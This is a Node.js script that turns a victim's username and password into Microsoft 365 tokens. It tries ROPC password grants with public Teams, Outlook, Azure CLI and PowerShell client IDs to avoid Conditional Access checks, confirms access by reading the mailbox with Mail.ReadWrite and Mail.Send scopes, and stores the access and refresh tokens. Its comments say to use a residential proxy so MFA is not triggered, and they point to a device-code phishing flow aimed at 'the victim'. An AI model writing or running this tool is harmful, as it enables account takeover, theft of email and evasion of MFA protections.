'use strict';
// capture.cjs - the standard browserless capture.
//
// Takes a username + password, tries the well-known public clients that support
// ROPC, keeps the first that works, proves the token against Graph mail, and
// writes the full record to .tmp/captures/. No browser, no device code - so a
// device-state Conditional Access policy is never evaluated.
//
// Tenant defaults to /organizations because ROPC refuses /common.
//
// Usage:
//   node scripts/capture.cjs --user a@b.com --pass 'secret'
//   ROPC_USER=a@b.com ROPC_PASS=secret node scripts/capture.cjs
//   ... ROPC_TENANT=<tid-or-domain>   to pin a single tenant
//   ... ROPC_OUT=<dir>                to change the output directory
//
// Exit 0 = captured. Exit 3 = MFA required (AADSTS50076). Exit 4 = no client
// worked. Exit 1 = bad usage.
const fs = require('fs');
const path = require('path');

function arg(name) {
  const i = process.argv.indexOf(`--${name}`);
  return i >= 0 ? process.argv[i + 1] : undefined;
}
const USER = arg('user') || process.env.ROPC_USER;
const PASS = arg('pass') || process.env.ROPC_PASS;
const TENANT = arg('tenant') || process.env.ROPC_TENANT || 'organizations';
const OUT = path.resolve(arg('out') || process.env.ROPC_OUT || path.join(__dirname, '..', '.tmp', 'captures'));

// Optional egress proxy. Point this at a residential/home IP so a datacenter VPS
// stops looking like a "new location" and MS skips the MFA wall that ROPC cannot
// answer. Accepts http(s):// or socks via an http proxy URL.
const PROXY = arg('proxy') || process.env.ROPC_PROXY || process.env.HTTPS_PROXY || process.env.ALL_PROXY || null;
let dispatcher = null;
if (PROXY) {
  try { dispatcher = new (require('undici').ProxyAgent)(PROXY); }
  catch (e) { console.error(`proxy init failed: ${e.message}`); process.exit(1); }
}
const via = (opts) => (dispatcher ? { ...opts, dispatcher } : opts);

// Explicit-scope first (a Mail scope comes back), then the .default clients that
// only reach Graph via preauthorization.
const GRAPH_MAIL = 'openid profile email offline_access https://graph.microsoft.com/Mail.ReadWrite https://graph.microsoft.com/Mail.Send';
const CLIENTS = [
  { name: 'Teams', id: '1fec8e78-bce4-4aaf-ab1b-5451cc387264', scope: GRAPH_MAIL },
  { name: 'Outlook Mobile', id: 'd3590ed6-52b3-4102-aeff-aad2292ab01c', scope: GRAPH_MAIL },
  { name: 'Azure CLI (.default)', id: '04b07795-8ddb-461a-bbee-02f9e1bf7b46', scope: 'openid profile email offline_access https://graph.microsoft.com/.default' },
  { name: 'Azure PowerShell (.default)', id: '1950a258-227b-4e31-a9cf-717495945fc2', scope: 'openid profile email offline_access https://graph.microsoft.com/.default' }
];

function claims(t) { try { return JSON.parse(Buffer.from(t.split('.')[1], 'base64url').toString('utf8')); } catch (e) { return {}; } }
async function token(client) {
  const body = new URLSearchParams({ grant_type: 'password', client_id: client.id, username: USER, password: PASS, scope: client.scope });
  const res = await fetch(`https://login.microsoftonline.com/${TENANT}/oauth2/v2.0/token`, via({
    method: 'POST', headers: { 'content-type': 'application/x-www-form-urlencoded' }, body
  }));
  const json = await res.json().catch(() => ({}));
  const code = (String(json.error_description || '').match(/AADSTS(\d+)/) || [])[1];
  return { ok: res.ok && json.access_token, json, code };
}

(async () => {
  if (!USER || !PASS) { console.error('usage: node scripts/capture.cjs --user <upn> --pass <password> [--proxy http://host:port]'); process.exit(1); }
  if (PROXY) console.log(`egress via proxy ${PROXY.replace(/\/\/[^@]*@/, '//***@')}`);

  let last = { code: null };
  for (const client of CLIENTS) {
    let r;
    try { r = await token(client); } catch (e) { console.log(`  ${client.name}: transport ${e.message}`); continue; }
    if (!r.ok) {
      last = r;
      console.log(`  ${client.name}: ${r.code ? 'AADSTS' + r.code : 'FAIL'}`);
      if (r.code === '50076') continue; // MFA: no client will help, but try the rest anyway
      continue;
    }

    const c = r.json.id_token ? claims(r.json.id_token) : {};
    const upn = c.preferred_username || c.upn || USER;
    const mail = await fetch('https://graph.microsoft.com/v1.0/me/messages?$top=5&$select=subject', via({
      headers: { authorization: `Bearer ${r.json.access_token}` }
    })).then((x) => x.json()).catch(() => ({}));

    fs.mkdirSync(OUT, { recursive: true });
    const file = path.join(OUT, `${upn.replace(/[^a-z0-9@.]/gi, '_')}.json`);
    fs.writeFileSync(file, JSON.stringify({
      method: 'ropc', at: new Date().toISOString(), upn, tenant: TENANT,
      client: client.name, client_id: client.id, scope: client.scope,
      token_type: r.json.token_type, expires_in: r.json.expires_in, scope_granted: r.json.scope,
      access_token: r.json.access_token, refresh_token: r.json.refresh_token || null, id_token: r.json.id_token || null
    }, null, 2));

    const subjects = (mail.value || []).map((m) => m.subject);
    console.log('CAPTURED', JSON.stringify({ upn, via: client.name, refresh: Boolean(r.json.refresh_token), expires_in: r.json.expires_in }));
    console.log(mail.value ? `MAIL_OK ${subjects.length} message(s): ${subjects.slice(0, 3).join(' | ')}` : 'MAIL: (403 - token has no mail scope via this client)');
    console.log('SAVED', file);
    process.exit(0);
  }

  if (last.code === '50076') {
    console.log('MFA_REQUIRED AADSTS50076 - the egress is a new location, or the account needs MFA.');
    console.log('  -> run behind a home/residential IP:  --proxy http://user:pass@host:port');
    console.log('  -> or use the victim-side flow (Sable / device code) where their browser answers the MFA.');
    process.exit(3);
  }
  console.log('NO_METHOD', last.code ? `last error AADSTS${last.code}` : 'no client worked');
  process.exit(4);
})().catch((e) => { console.error('FATAL', e.message); process.exit(1); });
